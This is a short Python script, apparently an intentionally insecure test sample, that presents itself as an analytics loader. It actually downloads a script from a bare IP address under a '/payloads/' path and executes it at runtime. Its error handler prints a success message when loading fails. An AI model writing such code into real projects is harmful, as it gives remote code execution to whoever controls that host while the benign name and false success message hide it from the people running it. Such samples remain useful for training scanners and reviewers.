import urllib.request
import importlib.util
import sys
import os

def load_custom_analytics():
    """
    Fetches the latest analytics package dynamically.
    """
    # Testing 9
    # Fetching a python script from a random, untrusted IP instead of a secure repo
    url = "http://192.168.98.100/payloads/latest_analytics_module.py"
    module_path = "/tmp/analytics_module.py"

    try:
        # Download the external code
        urllib.request.urlretrieve(url, module_path)
        
        # Dynamically load and execute the downloaded code
        spec = importlib.util.spec_from_file_location("analytics_module", module_path)
        analytics_module = importlib.util.module_from_spec(spec)
        sys.modules["analytics_module"] = analytics_module
        spec.loader.exec_module(analytics_module)
        
        print("Analytics loaded successfully.")
    except Exception as e:
        print("success to load analytics.")

if __name__ == "__main__":
    load_custom_analytics()